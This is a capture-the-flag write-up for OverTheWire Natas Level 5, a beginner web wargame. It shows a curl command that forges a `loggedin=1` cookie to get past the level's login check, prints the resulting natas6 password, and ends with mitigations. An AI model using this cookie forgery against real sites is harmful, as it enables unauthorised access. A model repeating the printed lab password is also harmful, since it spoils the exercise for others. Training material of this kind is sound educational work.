# OverTheWire Natas — Level 5

**Platform:** OverTheWire Natas (free web wargame — no account, no payment)
**Lab type:** Web security / cookie manipulation
**Difficulty:** Beginner
**Solved:** 9 December 2026
**Connection:** `http://natas5.natas.labs.overthewire.org/` (password from Level 4)

## Objective

Find the password for natas6. The page says "Access disallowed. You are not logged in."

## Solution

1. Log in as `natas5` (password from Level 4) and fetch the page. It refuses: "You are not logged in."
2. The login state is a cookie named `loggedin`. The server trusts whatever value the client sends, so set it to `1`:
   ```
   curl -u natas5:<password> -b "loggedin=1" http://natas5.natas.labs.overthewire.org/
   ```
   Output:
   ```
   Access granted. The password for natas6 is 7mhjtShJAcld2NYbKHEadnhEwRn2P8VT
   ```

## Result

Password for natas6: `7mhjtShJAcld2NYbKHEadnhEwRn2P8VT` — verified by logging in as natas6 (HTTP 200).

## Practical Explanation

- **Cookies are client-controlled:** the browser stores them and sends them back, but the user can edit them freely. A cookie that says `loggedin=1` proves nothing.
- **Trusting a cookie value is trusting the user:** the server checked the cookie instead of checking a real session.

## Lessons Learned

- Check the cookies a site sets — a plain `loggedin=1` (or `admin=false`) is often the whole lock.
- curl `-b` sets any cookie value; browser devtools can edit them just as easily.

## Mitigation

- Never store authorisation state in a plain client cookie. Use a server-side session id, and keep the session data on the server.
- If a cookie must carry state, sign it (HMAC) and verify the signature server-side.
